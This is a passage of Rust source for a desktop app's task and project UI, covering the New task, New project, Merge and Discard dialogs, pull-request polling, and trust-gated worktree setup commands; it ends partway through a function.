//! Code mode's projects and tasks: the project headers and task rows in the sidebar, the task
//! header above the tabs, and the New task, New project and Merge dialogs.

use std::path::PathBuf;

use gpui::{AnyElement, Context, Div, Entity, Focusable, FontWeight, Window, div, prelude::*, px};
use loomfox_agents::catalog::AgentSpec;
use loomfox_core::project::{self, NewProject, ProjectKind, Source};
use loomfox_core::task::{self, NewTask, TaskError, TaskStatus};

use crate::shell::Shell;
use crate::tokens::brand;
use crate::data::{CompanyView, TaskRow, WorktreeRow};
use crate::tabs::Tab;
use crate::shell::organisms::terminal_view::Launch;
use crate::tokens::theme::Theme;
use crate::ui::button::{Button, ButtonVariant};
use crate::ui::checkbox::Checkbox;
use crate::ui::dialog::Dialog;
use crate::ui::dropdown_menu::{DropdownMenu, MenuItem};
use crate::ui::input::TextInput;

use crate::ui::label::Label;
use crate::ui::textarea::Textarea;

pub(in crate::shell) struct NewTaskForm {
    pub open: bool,
    pub project: usize,
    pub title: Entity<TextInput>,
    pub body: Entity<TextInput>,
    /// A fox id; None for nobody.
    pub fox: Option<String>,
    /// The agent to start in it; None for a blank terminal.
    pub agent: Option<String>,
    /// Opened from a worker's "New task for {name}": the worker and its agent are already
    /// chosen, so the dialog asks only for the project and the task.
    pub for_worker: bool,
    pub project_open: bool,
    /// Create from: the branch to make it from, the repository's branches, and the one checked
    /// out now.
    pub base: Option<String>,
    pub base_open: bool,
    pub branches: Vec<String>,
    pub current: Option<String>,
    /// What it is made from (the icon tabs), and the menus open in it.
    pub from: crate::shell::organisms::new_worktree::CreateFrom,
    pub bot_open: bool,
    pub agent_open: bool,
    pub run_open: bool,
    pub add_open: bool,
    /// The name used when the field is left empty.
    pub fallback: String,
    /// gh is signed in and the globe uses it: the GitHub tab works.
    pub gh_ready: bool,
    /// The composer's body, focused when a chip in it is clicked, so ⌘↵ still reaches it.
    pub focus: gpui::FocusHandle,
    pub busy: bool,
    pub error: Option<String>,
}

/// Where a new project's files come from, as the dialog offers it.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub(in crate::shell) enum SourceChoice {
    NewRepo,
    Clone,
    Existing,
    Plain,
}

pub(in crate::shell) struct NewProjectForm {
    pub open: bool,
    pub name: Entity<TextInput>,
    pub url: Entity<TextInput>,
    pub source: SourceChoice,
    /// For an existing folder: code (a git repository) or folder.
    pub kind: ProjectKind,
    pub folder: Option<PathBuf>,
    /// For a clone or an existing git folder: let the repository's own hooks and filters run.
    pub trust_hooks: bool,
    pub busy: bool,
    /// The last clone progress line.
    pub progress: Option<String>,
    pub error: Option<String>,
}

pub(in crate::shell) struct MergeForm {
    pub open: bool,
    /// The task row's folder, which names the row.
    pub path: PathBuf,
    pub commits: Vec<String>,
    pub files: Vec<String>,
    pub dirty: Vec<String>,
    pub commit_all: bool,
    pub busy: bool,
    pub error: Option<String>,
    /// The local branch it merges into (`task::base_branch`), once read.
    pub base: Option<String>,
    /// Where its folder stood in the diff you reviewed, when opened from Review changes: the
    /// merge takes exactly that, checked again just before it runs.
    pub reviewed: Option<loomfox_core::task::Reviewed>,
    /// What merging `reviewed` puts on the base, as the preview worked it out and showed it:
    /// the merge commits exactly this, or nothing.
    pub shown: Option<loomfox_core::task::MergeShown>,
    /// Its folder is a git checkout, so Merge needs `reviewed`: without it, nothing merges.
    pub needs_reviewed: bool,
    /// Its preview read without an error, of the commit `reviewed` names when it needs one:
    /// Merge stays disabled, and confirm refuses, until it has.
    pub previewed: bool,
    /// Every line of `shown`, as Review changes draws a diff: built from `shown.files` and
    /// nothing else, once the preview binds it.
    pub diff: Option<Entity<crate::shell::organisms::diff_view::DiffView>>,
    /// The merge tree `diff` was built from: Merge waits until it is `shown.tree`.
    pub diff_tree: Option<String>,
    /// `shown` holds more lines than the form draws ([`MERGE_LINES_SHOWN`]): no diff is drawn,
    /// and Merge refuses rather than merge what wasn't shown.
    pub diff_capped: bool,
    /// Counts each opening, so a preview that lands after the form was opened again is dropped.
    pub opened: u64,
    /// The window's height when it opened, which sizes the diff's box so the footer stays in view.
    pub viewport_h: f32,
}

/// The Merge form's diff box: as tall as the window leaves once the title, the commits and
/// files (at their tallest) and the footer are in, between 160 and 340 points.
fn merge_diff_height(viewport_h: f32) -> f32 {
    (viewport_h - 530.0).clamp(160.0, 340.0)
}

/// The most lines the Merge form draws. A merge holding more isn't drawn at all, and the form
/// refuses it (`diff.merge_too_large`): nothing merges unseen.
pub(in crate::shell) const MERGE_LINES_SHOWN: usize = 10_000;

impl MergeForm {
    /// Whether the diff Merge needs is drawn: the one `shown` binds, every line of it. A form
    /// that binds nothing (a task merged before, a folder project) needs none.
    pub(in crate::shell) fn diff_ready(&self) -> bool {
        if !self.needs_reviewed {
            return true;
        }
        match (&self.shown, &self.diff) {
            (Some(shown), Some(_)) => shown.complete && !self.diff_capped && self.diff_tree.as_deref() == Some(shown.tree.as_str()),
            _ => false,
        }
    }

    /// [`Self::diff_ready`], and the files drawn are exactly `shown.files` as read: checked on
    /// confirm, where it costs one read of each file.
    pub(in crate::shell) fn diff_shows_shown(&self, cx: &gpui::App) -> bool {
        if !self.needs_reviewed {
            return true;
        }
        let (Some(shown), Some(diff)) = (&self.shown, &self.diff) else { return false };
        let read: Vec<_> = shown.files.iter().map(loomfox_core::review::read_file).collect();
        self.diff_ready() && diff.read(cx).files() == read.as_slice()
    }
}

pub(in crate::shell) struct DiscardForm {
    pub open: bool,
    pub path: PathBuf,
    /// Uncommitted files, once a discard was refused for them; the next confirm forces.
    pub dirty: Vec<String>,
    /// The branch and how many of its commits its base doesn't have, once a discard was refused
    /// for them; the next confirm deletes it anyway (`git branch -D`).
    pub unmerged: Option<(String, usize)>,
    pub busy: bool,
    pub error: Option<String>,
}

pub(in crate::shell) struct TaskUi {
    pub new_task: NewTaskForm,
    pub new_project: NewProjectForm,
    pub merge: MergeForm,
    pub discard: DiscardForm,
    /// The task header's status menu and overflow menu.
    pub status_open: bool,
    pub more_open: bool,
    /// Each shown session as the poll last read it, off the UI thread (render only reads it).
    pub jobs: std::cell::RefCell<std::collections::HashMap<PathBuf, crate::shell::organisms::agent_cards::JobsSeen>>,
    /// The sessions the cards showed since the poll last looked (true: with their jobs).
    pub jobs_wanted: std::cell::RefCell<std::collections::HashMap<PathBuf, bool>>,
    /// Why the last task action failed, shown in the task header.
    pub error: Option<String>,
    /// "Copied" after Copy branch.
    pub copied: bool,
    /// Each task's pull request (by folder) as `gh` last reported it.
    pub prs: std::collections::HashMap<PathBuf, loomfox_core::pr::Pr>,
    /// The task (by folder) whose pull request is being opened.
    pub pr_busy: Option<PathBuf>,
}

impl TaskUi {
    pub fn new(cx: &mut Context<Shell>) -> Self {
        // New worktree's branch and preview follow the name as it is typed.
        let title = cx.new(|cx| TextInput::new(cx).bare().placeholder("Type a name, #1234, branch or GitHub URL"));
        cx.observe(&title, |_, _, cx| cx.notify()).detach();
        Self {
            new_task: NewTaskForm {
                open: false,
                project: 0,
                title,
                body: cx.new(|cx| {
                    Textarea::new(cx)
                        .placeholder("What this worktree is for. The agent gets it as its first message.")
                }),
                fox: None,
                agent: None,
                for_worker: false,
                project_open: false,
                base: None,
                base_open: false,
                branches: Vec::new(),
                current: None,
                from: Default::default(),
                bot_open: false,
                agent_open: false,
                run_open: false,
                add_open: false,
                fallback: String::new(),
                gh_ready: false,
                focus: cx.focus_handle(),
                busy: false,
                error: None,
            },
            new_project: NewProjectForm {
                open: false,
                name: cx.new(|cx| TextInput::new(cx).placeholder("Project name")),
                url: cx.new(|cx| TextInput::new(cx).placeholder("Repository URL, e.g. https://github.com/you/app.git")),
                // Inline in a company with no projects, a folder you already have comes first.
                source: SourceChoice::Existing,
                kind: ProjectKind::Code,
                folder: None,
                trust_hooks: false,
                busy: false,
                progress: None,
                error: None,
            },
            merge: MergeForm {
                open: false,
                path: PathBuf::new(),
                commits: Vec::new(),
                files: Vec::new(),
                dirty: Vec::new(),
                commit_all: false,
                busy: false,
                error: None,
                base: None, reviewed: None, shown: None, needs_reviewed: false, previewed: false,
                diff: None, diff_tree: None, diff_capped: false, opened: 0, viewport_h: 0.0,
            },
            discard: DiscardForm { open: false, path: PathBuf::new(), dirty: Vec::new(), unmerged: None, busy: false, error: None },
            status_open: false,
            more_open: false,
            jobs: Default::default(),
            jobs_wanted: Default::default(),
            error: None,
            copied: false,
            prs: std::collections::HashMap::new(),
            pr_busy: None,
        }
    }
}

pub(in crate::shell) fn error_box(error: String, theme: &Theme) -> Div {
    div()
        .p_2()
        .rounded(px(6.0))
        .border_1()
        .border_color(theme.destructive)
        .text_xs()
        .text_color(theme.destructive)
        .child(error)
}

impl Shell {
    pub(in crate::shell) fn company_view(&self) -> Option<&CompanyView> {
        self.current_company()
    }

    /// An agent's display name from its catalog id.
    pub(in crate::shell) fn agent_label(&self, id: &str) -> String {
        self.agents.specs.iter().find(|spec| spec.id == id).map(|spec| spec.name.clone()).unwrap_or_else(|| id.into())
    }

    /// The agents found on this machine, in catalog order.
    pub(in crate::shell) fn installed_agents(&self) -> Vec<AgentSpec> {
        self.agents
            .specs
            .iter()
            .filter(|spec| self.agents.found.get(&spec.command).is_some_and(Option::is_some))
            .cloned()
            .collect()
    }

    /// The project (its core view) and task of a row.
    fn task_parts(&self, path: &PathBuf) -> Option<(loomfox_core::Project, WorktreeRow, Vec<String>)> {
        let company = self.company_view()?;
        let row = company.rows.iter().find(|row| &row.path == path)?.clone();
        let project = company.projects.get(row.project)?;
        Some((loomfox_core::Project::open(project.path.clone()), row, company.foxes.clone()))
    }

    // Actions.

    pub(in crate::shell) fn open_new_task(&mut self, project: usize, window: &mut Window, cx: &mut Context<Self>) {
        let agent = self
            .agents
            .default_agent()
            .map(|spec| spec.id)
            .or_else(|| self.installed_agents().first().map(|spec| spec.id.clone()));
        let form = &mut self.tasks.new_task;
        form.open = true;
        form.agent = agent;
        form.for_worker = false;
        form.project_open = false;
        form.base_open = false;
        form.busy = false;
        form.error = None;
        form.bot_open = false;
        form.agent_open = false;
        form.run_open = false;
        form.add_open = false;
        self.reset_new_worktree_fields(window, cx);
        self.set_create_from(crate::shell::organisms::new_worktree::CreateFrom::Name, cx);
        self.check_new_worktree_github(cx);
        self.pick_new_worktree_project(project, window, cx);
        self.assign_new_worktree(None, cx);
        let handle = self.tasks.new_task.title.read(cx).focus_handle(cx);
        window.focus(&handle, cx);
        cx.notify();
    }

    /// An empty name (a random one stands in), and an empty note.
    fn reset_new_worktree_fields(&mut self, window: &mut Window, cx: &mut Context<Self>) {
        let seed = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|time| time.as_nanos() as u64)
            .unwrap_or_default();
        self.tasks.new_task.fallback = crate::shell::organisms::new_worktree::random_name(seed);
        let form = &self.tasks.new_task;
        form.title.update(cx, |input, cx| input.set_text("", window, cx));
        form.body.update(cx, |input, cx| input.set_text("", window, cx));
    }

    /// Create: what the tab and the field name (a pull request or issue read with gh first),
    /// then the worktree, its branch and its agent.
    pub(in crate::shell) fn create_task(&mut self, window: &mut Window, cx: &mut Context<Self>) {
        use crate::shell::organisms::new_worktree::Ask;
        if self.tasks.new_task.busy {
            return;
        }
        match self.new_worktree_ask(cx) {
            Some(Ask::Ready(plan)) => self.create_planned(plan, window, cx),
            Some(Ask::Wrong(error)) => {
                self.tasks.new_task.error = Some(error);
                cx.notify();
            },
            Some(Ask::GitHub(reference)) => {
                let Some(repo) = self.company_view().and_then(|company| company.projects.get(self.tasks.new_task.project)).and_then(|p| p.repo.clone())
                else {
                    return;
                };
                self.tasks.new_task.busy = true;
                self.tasks.new_task.error = None;
                cx.notify();
                let job = cx.background_executor().spawn(async move { loomfox_core::github::lookup(&repo, reference) });
                cx.spawn_in(window, async move |this, cx| {
                    let result = job.await;
                    let _ = this.update_in(cx, |this, window, cx| {
                        this.tasks.new_task.busy = false;
                        match result {
                            Ok(item) => {
                                let plan = this.new_worktree_plan_from(&item);
                                this.create_planned(plan, window, cx);
                            },
                            Err(error) => this.tasks.new_task.error = Some(error),
                        }
                        cx.notify();
                    });
                })
                .detach();
            },
            None => {},
        }
    }

    fn create_planned(&mut self, plan: crate::shell::organisms::new_worktree::Plan, window: &mut Window, cx: &mut Context<Self>) {
        let Some(company) = self.company_view() else { return };
        let form = &self.tasks.new_task;
        let Some(project) = company.projects.get(form.project) else { return };
        let project = loomfox_core::Project::open(project.path.clone());
        let code = project.repo().is_some();
        let typed = form.body.read(cx).text().trim().to_string();
        let new = NewTask {
            title: plan.title,
            body: if typed.is_empty() { plan.body } else { typed },
            fox: form.fox.clone(),
            agent: form.agent.clone(),
            base: plan.base.filter(|_| code),
            branch: code.then_some(plan.branch),
            goal: None,
            parent: None,
            deps: Vec::new(),
            sparse: Vec::new(),
            by: None,
        };
        if new.title.is_empty() {
            self.tasks.new_task.error = Some("Give it a name.".into());
            cx.notify();
            return;
        }
        let spec = form.agent.as_deref().and_then(|id| self.agents.specs.iter().find(|spec| spec.id == id).cloned());
        let root = self.root.clone();
        let numbers = self.loads.numbers();
        self.tasks.new_task.busy = true;
        self.tasks.new_task.error = None;
        cx.notify();
        let setup_project = project.clone();
        let job = cx.background_executor().spawn(async move {
            let made = task::create(&project, &new)?;
            let (made, note) = task::start_noting(&project, &made)?;
            let read = crate::shell::loads::Read::now(&numbers, root);
            Ok::<_, String>((made, note, read))
        });
        cx.spawn_in(window, async move |this, cx| {
            let result = job.await;
            let _ = this.update_in(cx, |this, window, cx| {
                this.tasks.new_task.busy = false;
                match result {
                    Ok((made, note, read)) => {
                        this.tasks.new_task.open = false;
                        this.show_read(read, cx);
                        let path = this.row_path(&made.dir).unwrap_or(made.dir.clone());
                        let (launch, prompt) = match spec {
                            Some(spec) => (Launch::Agent(spec), Some(task_prompt(&made.title, &made.body))),
                            None => (Launch::Shell, None),
                        };
                        // Started from an older copy of origin: one line saying so.
                        this.tasks.error = this.run_worktree_setup(&setup_project, &made, cx).or(note);
                        this.open_tab_with(&path, launch, made.fox.clone(), prompt, cx);
                        this.select_worktree(Some(path), window, cx);
                    },
                    Err(error) => this.tasks.new_task.error = Some(error),
                }
                cx.notify();
            });
        })
        .detach();
    }

    /// Runs `project`'s setup command in the worktree just made for `made`, in a tab named
    /// Setup there (its exit shows as the tab's status; a failure marks the worktree). Returns
    /// why it didn't run, when there is a command that didn't.
    pub(in crate::shell) fn run_worktree_setup(
        &mut self,
        project: &loomfox_core::Project,
        made: &task::Task,
        cx: &mut Context<Self>,
    ) -> Option<String> {
        use loomfox_core::worktree_setup::{Plan, plan};
        let command = match plan(project) {
            Plan::Nothing => return None,
            Plan::Untrusted => {
                return Some(
                    "Setup didn't run. Trust this project to run its setup: Settings, the project, Agent folder trust."
                        .into(),
                );
            },
            Plan::Changed => {
                return Some(
                    "Setup didn't run: it was changed outside Settings. Review it in the project's settings.".into(),
                );
            },
            Plan::Run(command) => command,
        };
        let path = self.row_path(&made.dir).unwrap_or(made.dir.clone());
        let mut env = std::collections::HashMap::new();
        if let Some(company) = self.company_view() {
            env.insert("LOOMFOX_COMPANY".to_string(), company.name.clone());
        }
        env.insert("LOOMFOX_PROJECT".to_string(), project.id.clone());
        env.insert("LOOMFOX_TASK".to_string(), made.key.clone());
        if let Some(repo) = project.repo() {
            env.insert("LOOMFOX_REPO".to_string(), repo.to_string_lossy().into_owned());
        }
        let mono = self.mono.clone();
        let dir = made.dir.clone();
        let view = cx.new(|cx| {
            crate::shell::organisms::terminal_view::TerminalView::command("Setup".into(), command, dir, env, mono, cx)
        });
        cx.observe(&view, |_, _, cx| cx.notify()).detach();
        cx.subscribe(&view, |this, _, _: &crate::shell::organisms::terminal_view::Exited, cx| this.refresh(cx)).detach();
        self.push_tab(&path, crate::tabs::OpenTab { tab: Tab::Terminal(view), fox: None, name: Some("Setup".into()) }, cx);
        cx.notify();
        None
    }

    pub(in crate::shell) fn open_discard(&mut self, path: PathBuf, cx: &mut Context<Self>) {
        self.tasks.more_open = false;
        self.tasks.discard = DiscardForm { open: true, path, dirty: Vec::new(), unmerged: None, busy: false, error: None };
        cx.notify();
    }

    /// Discards the task; refused while its folder has uncommitted changes, until confirmed
    /// again with those files shown.
    fn confirm_discard(&mut self, window: &mut Window, cx: &mut Context<Self>) {
        let path = self.tasks.discard.path.clone();
        let force = !self.tasks.discard.dirty.is_empty() || self.tasks.discard.unmerged.is_some();
        let Some((project, row, foxes)) = self.task_parts(&path) else { return };
        let Some(key) = row.task.map(|task| task.key) else { return };
        let root = self.root.clone();
        let numbers = self.loads.numbers();
        self.tasks.discard.busy = true;
        self.tasks.discard.error = None;
        cx.notify();
        let job = cx.background_executor().spawn(async move {
            let item = task::get(&project, &foxes, &key).map_err(TaskError::Message)?;
            task::discard(&project, &item, force)?;
            let read = crate::shell::loads::Read::now(&numbers, root);
            Ok::<_, TaskError>(read)
        });
        cx.spawn_in(window, async move |this, cx| {
            let result = job.await;
            let _ = this.update_in(cx, |this, window, cx| {
                this.tasks.discard.busy = false;
                match result {
                    Ok(read) => {
                        this.tasks.discard.open = false;
                        // Only now: the programs in the removed folder have nothing left to do.
                        if let Some(set) = this.tab_sets.remove(&path) {
                            for tab in set.panes.into_values().flat_map(|pane| pane.tabs) {
                                if let Some(view) = tab.terminal() {
                                    view.update(cx, |view, _| view.close());
                                }
                            }
                        }
                        this.show_read(read, cx);
                        let first = this.rows().first().map(|row| row.path.clone());
                        this.select_worktree(first, window, cx);
                    },
                    Err(TaskError::Dirty(files)) => this.tasks.discard.dirty = files,
                    Err(TaskError::Unmerged { branch, commits, dirty }) => {
                        this.tasks.discard.unmerged = Some((branch, commits));
                        this.tasks.discard.dirty = dirty;
                    },
                    Err(error) => this.tasks.discard.error = Some(error.to_string()),
                }
                cx.notify();
            });
        })
        .detach();
    }

    /// Open pull request: pushes the task's branch and opens its pull request with `gh`, off the
    /// UI thread; what went wrong (no gh, signed out, uncommitted work) shows in the header.
    pub(in crate::shell) fn open_pull_request(&mut self, path: PathBuf, cx: &mut Context<Self>) {
        let Some((project, row, _)) = self.task_parts(&path) else { return };
        let Some(info) = row.task.clone() else { return };
        let item = task_of(&row, &info);
        // One at a time: the panel button says it is under way.
        if self.tasks.pr_busy.is_some() {
            return;
        }
        self.tasks.pr_busy = Some(path.clone());
        self.tasks.error = None;
        cx.notify();
        let root = self.root.clone();
        let numbers = self.loads.numbers();
        let job = cx.background_executor().spawn(async move {
            let (_, pr) = loomfox_core::pr::open(&project, &item)?;
            let read = crate::shell::loads::Read::now(&numbers, root);
            Ok::<_, String>((pr, read))
        });
        cx.spawn(async move |this, cx| {
            let result = job.await;
            let _ = this.update(cx, |this, cx| {
                this.tasks.pr_busy = None;
                match result {
                    Ok((pr, read)) => {
                        this.tasks.prs.insert(path.clone(), pr);
                        this.show_read(read, cx);
                    },
                    Err(error) => this.tasks.error = Some(error),
                }
                cx.notify();
            });
        })
        .detach();
    }

    /// Follows the current company's pull requests slowly: their state and checks, and a task
    /// whose pull request merged on GitHub goes Done (then the board reloads).
    pub(in crate::shell) fn watch_pull_requests(&mut self, cx: &mut Context<Self>) {
        let every = std::env::var("LOOMFOX_PR_POLL_MS")
            .ok()
            .filter(|_| cfg!(feature = "screenshot"))
            .and_then(|ms| ms.parse().ok())
            .map(std::time::Duration::from_millis)
            .unwrap_or(std::time::Duration::from_secs(90));
        cx.spawn(async move |this, cx| {
            loop {
                let Ok((asks, root, numbers)) = this.update(cx, |this, _| {
                    let asks: Vec<(PathBuf, loomfox_core::Project, task::Task)> = this
                        .company_view()
                        .map(|company| {
                            company
                                .rows
                                .iter()
                                .filter(|row| row.task.as_ref().is_some_and(|task| task.pr.is_some()))
                                .filter_map(|row| {
                                    let project = company.projects.get(row.project)?;
                                    let item = task_of(row, row.task.as_ref()?);
                                    Some((row.path.clone(), loomfox_core::Project::open(project.path.clone()), item))
                                })
                                .collect()
                        })
                        .unwrap_or_default();
                    (asks, this.root.clone(), this.loads.numbers())
                }) else {
                    return;
                };
                if !asks.is_empty() {
                    let seen = cx
                        .background_executor()
                        .spawn(async move {
                            let mut merged = false;
                            let mut seen = Vec::new();
                            for (path, project, item) in asks {
                                if let Ok((after, Some(pr))) = loomfox_core::pr::sync(&project, &item) {
                                    merged |= after.status != item.status;
                                    seen.push((path, pr));
                                }
                            }
                            let reload = merged.then(|| crate::shell::loads::Read::now(&numbers, root));
                            (seen, reload)
                        })
                        .await;
                    let _ = this.update(cx, |this, cx| {
                        let (seen, reload) = seen;
                        // The same pull requests as last time: nothing to redraw.
                        let mut changed = false;
                        for (path, pr) in seen {
                            changed |= this.tasks.prs.insert(path, pr.clone()).as_ref() != Some(&pr);
                        }
                        if let Some(read) = reload {
                            this.show_read(read, cx);
                        }
                        if changed {
                            cx.notify();
                        }
                    });
                }
                cx.background_executor().timer(every).await;
            }
        })
        .detach();
    }

    /// Merge…: what would be merged, in a confirm dialog.
    pub(in crate::shell) fn open_merge(&mut self, path: PathBuf, window: &mut Window, cx: &mut Context<Self>) {
        self.open_merge_reviewed(path, None, None, window, cx);
    }

    /// The screenshot harness's way into [`Self::open_merge`].
    #[cfg_attr(not(feature = "screenshot"), allow(dead_code))]
    pub fn show_merge(&mut self, path: PathBuf, window: &mut Window, cx: &mut Context<Self>) {
        self.open_merge(path, window, cx);
    }

    /// The merge dialog, bound to `reviewed` (where the folder stood in the diff shown) if given.
    /// `read`: what Review changes showed for `reviewed` ([`task::merge_shown`]); Merge goes
    /// ahead only if the preview works out exactly the same.
    pub(in crate::shell) fn open_merge_reviewed(
        &mut self,
        path: PathBuf,
        reviewed: Option<loomfox_core::task::Reviewed>,
        read: Option<task::MergeShown>,
        window: &mut Window,
        cx: &mut Context<Self>,
    ) {
        let Some((project, row, foxes)) = self.task_parts(&path) else { return };
        let Some(info) = row.task.clone() else { return };
        let item = task_of(&row, &info);
        let dir = row.path.clone();
        // Decided here, before anything runs: a code project's merge needs a reviewed spot,
        // whether or not its folder is there, and keeps needing one whatever the preview job
        // does (an error included). Only a job that finds nothing to merge (a task merged
        // before) lets it go.
        let code = project.kind == ProjectKind::Code;
        let form = &mut self.tasks.merge;
        form.open = true;
        form.path = path;
        form.reviewed = None;
        form.shown = None;
        form.needs_reviewed = code || reviewed.is_some();
        form.previewed = false;
        form.diff = None;
        form.diff_tree = None;
        form.diff_capped = false;
        form.opened += 1;
        form.viewport_h = window.viewport_size().height.as_f32();
        let opened = form.opened;
        form.commits.clear();
        form.files.clear();
        form.dirty.clear();
        form.commit_all = false;
        form.busy = true;
        form.error = None;
        form.base = item.base.as_deref().map(|base| task::merge_target(base).to_string());
        cx.notify();
        let job = cx.background_executor().spawn(async move {
            // Nothing to merge: Merge only marks it Done (read from its own record, which
            // knows whether it was merged before).
            if task::get(&project, &foxes, &item.key).is_ok_and(|stored| task::merge_only_marks_done(&project, &stored)) {
                return Ok::<_, String>(None);
            }
            // A checkout's merge binds to where it stood while this preview was read (the same
            // before and after, its branch's tip with it), and to what you reviewed when Merge
            // came from Review changes. A folder that's gone can't be read: nothing binds.
            let before = crate::shell::organisms::review_changes::spot_now(&dir)?;
            let repo = project.repo().ok_or_else(|| format!("{} has no repository.", project.name))?;
            let tip = || item.branch.as_deref().and_then(|branch| loomfox_core::git::commit_of(&repo, &format!("refs/heads/{branch}")));
            let tip_before = tip();
            let base = task::base_branch(&repo, &item).map(|base| task::merge_target(&base).to_string());
            let commits = task::merge_commits(&project, &item)?.iter().map(|line| loomfox_core::visible::escaped(line)).collect::<Vec<_>>();
            // What merging puts on the base, from objects (as landing works it out): the base's
            // commit, the merge with the reviewed spot (uncommitted and untracked files
            // included) and its diff of checked bytes.
            let shown = task::merge_shown(&project, &item, &before)?;
            let dirty = loomfox_core::git::dirty_files(&dir)?;
            let after = crate::shell::organisms::review_changes::spot_now(&dir)?;
            let steady = after == before && tip() == tip_before && tip_before.as_deref() == Some(before.head.as_str());
            // A file that can't be shown exactly (what doesn't print as itself, lines padded out
            // of view, a submodule): nothing is bound, the same rule as landing.
            let hidden = !shown.complete;
            // What Review changes showed must be this very result.
            let same = reviewed.is_none() || read.as_ref() == Some(&shown);
            let seen = (steady && !hidden && same && reviewed.as_ref().is_none_or(|reviewed| *reviewed == before)).then_some(before);
            let names = shown.files.iter().map(|file| loomfox_core::visible::escaped(&file.path)).collect::<Vec<_>>();
            let dirty = dirty.iter().map(|name| loomfox_core::visible::escaped(name)).collect::<Vec<_>>();
            Ok(Some((base, commits, names, dirty, seen.map(|seen| (seen, shown)), hidden)))
        });
        cx.spawn_in(window, async move |this, cx| {
            let result = job.await;
            let _ = this.update(cx, |this, cx| {
                let mono = this.mono.clone();
                let form = &mut this.tasks.merge;
                // Opened again since (another row, or the same one): this read is stale.
                if form.opened != opened {
                    return;
                }
                form.busy = false;
                match result {
                    // Merged before: it only becomes Done again.
                    Ok(None) => {
                        form.needs_reviewed = false;
                        form.previewed = true;
                    },
                    Ok(Some((base, commits, files, dirty, seen, hidden))) => {
                        if hidden {
                            form.error = Some(t!("diff.merge_hidden").into_owned());
                        } else if seen.is_none() {
                            form.error = Some(t!("diff.merge_moved").into_owned());
                        }
                        // Previewed: of the very commit the reviewed spot names.
                        form.previewed = seen.is_some();
                        let (reviewed, shown) = seen.unzip();
                        // The diff drawn is the bound result's own files, every line of them,
                        // or none at all when there are more than the form draws.
                        if let Some(shown) = &shown {
                            let files: Vec<_> = shown.files.iter().map(loomfox_core::review::read_file).collect();
                            let lines: usize = files.iter().map(crate::shell::organisms::diff_view::line_count).sum();
                            if lines > MERGE_LINES_SHOWN {
                                form.diff_capped = true;
                                form.error = Some(t!("diff.merge_too_large", lines = lines, most = MERGE_LINES_SHOWN).into_owned());
                            } else {
                                let base = base.clone().or(form.base.clone()).unwrap_or_default();
                                form.diff = Some(cx.new(|cx| crate::shell::organisms::diff_view::DiffView::for_merge(base, files, mono, cx)));
                                form.diff_tree = Some(shown.tree.clone());
                            }
                        }
                        form.reviewed = reviewed;
                        form.shown = shown;
                        form.base = base.or(form.base.take());
                        form.commits = commits;
                        form.files = files;
                        form.commit_all = !dirty.is_empty();
                        form.dirty = dirty;
                    },
                    Err(error) => form.error = Some(error),
                }
                cx.notify();
            });
        })
        .detach();
    }

    fn confirm_merge(&mut self, window: &mut Window, cx: &mut Context<Self>) {
        let path = self.tasks.merge.path.clone();
        let commit_all = self.tasks.merge.commit_all;
        let reviewed = self.tasks.merge.reviewed.clone();
        let shown = self.tasks.merge.shown.clone();
        let needs_reviewed = self.tasks.merge.needs_reviewed;
        if !self.tasks.merge.previewed || (needs_reviewed && (reviewed.is_none() || shown.is_none())) {
            // Its preview failed, or what it would merge wasn't read steadily: nothing merges
            // until it is.
            self.tasks.merge.error = Some(t!("diff.merge_moved").into_owned());
            cx.notify();
            return;
        }
        // Nothing merges that the form didn't draw, line by line, from the very result it binds.
        if !self.tasks.merge.diff_shows_shown(cx) {
            let capped = self.tasks.merge.diff_capped;
            if !capped {
                self.tasks.merge.error = Some(t!("diff.merge_unread").into_owned());
            }
            cx.notify();
            return;
        }
        let Some((project, row, foxes)) = self.task_parts(&path) else { return };
        let Some(key) = row.task.map(|task| task.key) else { return };
        let root = self.root.clone();
        let numbers = self.loads.numbers();
        self.tasks.merge.busy = true;
        self.tasks.merge.error = None;
        cx.notify();
        let job = cx.background_executor().spawn(async move {
            let item = task::get(&project, &foxes, &key).map_err(TaskError::Message)?;
            let done = if needs_reviewed {
                task::merge_reviewed(&project, &item, commit_all, reviewed.as_ref(), shown.as_ref())?
            } else if task::merge_only_marks_done(&project, &item) {
                // Still nothing to merge: only marked Done, so nothing unreviewed can merge here.
                task::set_status(&project, &item, TaskStatus::Done).map_err(TaskError::Message)?
            } else {
                return Err(TaskError::Moved(format!("Task {key} changed after its merge was previewed, so nothing was merged.")));
            };
            let read = crate::shell::loads::Read::now(&numbers, root);
            Ok::<_, TaskError>((done, read))
        });
        cx.spawn_in(window, async move |this, cx| {
            let result = job.await;
            let _ = this.update_in(cx, |this, window, cx| {
                this.tasks.merge.busy = false;
                match result {
                    Ok((done, read)) => {
                        this.tasks.merge.open = false;
                        // The task's folder is gone, so Review changes closes; its header says
                        // what was merged. Its sessions keep their rows and their last state
                        // until you close them: a merge closes nothing and ends no program.
                        this.forget_work(&path);
                        this.show_read(read, cx);
                        let path = this.row_path(&done.dir).unwrap_or(done.dir);
                        this.select_worktree(Some(path), window, cx);
                    },
                    Err(TaskError::Moved(_)) => {
                        // What you reviewed isn't what's there now: read it again, merge nothing.
                        this.tasks.merge.error = Some(t!("diff.merge_moved").into_owned());
                        this.right.asked.borrow_mut().remove(&path);
                        this.want_work(&path, cx);
                    },
                    Err(TaskError::Dirty(files)) => {
                        this.tasks.merge.dirty = files;
                        this.tasks.merge.error =
                            Some("The task folder has uncommitted changes. Tick Commit all to include them.".into());
                    },
                    Err(error) => {
                        let text = format!("Merge stopped: {error}");
                        this.log_activity(&path, crate::activity::Kind::MergeFailed, text, None, None);
                        this.tasks.merge.error = Some(error.to_string());
                    },
                }
                cx.notify();
            });
        })
        .detach();
    }

    /// Create new project…: a name, then a git repository or a plain folder.
    pub(in crate::shell) fn open_new_project(&mut self, window: &mut Window, cx: &mut Context<Self>) {
        self.reset_project_form(SourceChoice::NewRepo, window, cx);
        let handle = self.tasks.new_project.name.read(cx).focus_handle(cx);
        window.focus(&handle, cx);
    }

    /// Clone from URL…: one field, and the hooks box.
    pub(in crate::shell) fn open_clone_project(&mut self, window: &mut Window, cx: &mut Context<Self>) {
        self.reset_project_form(SourceChoice::Clone, window, cx);
        let handle = self.tasks.new_project.url.read(cx).focus_handle(cx);
        window.focus(&handle, cx);
    }

    fn reset_project_form(&mut self, source: SourceChoice, window: &mut Window, cx: &mut Context<Self>) {
        let form = &mut self.tasks.new_project;
        form.open = true;
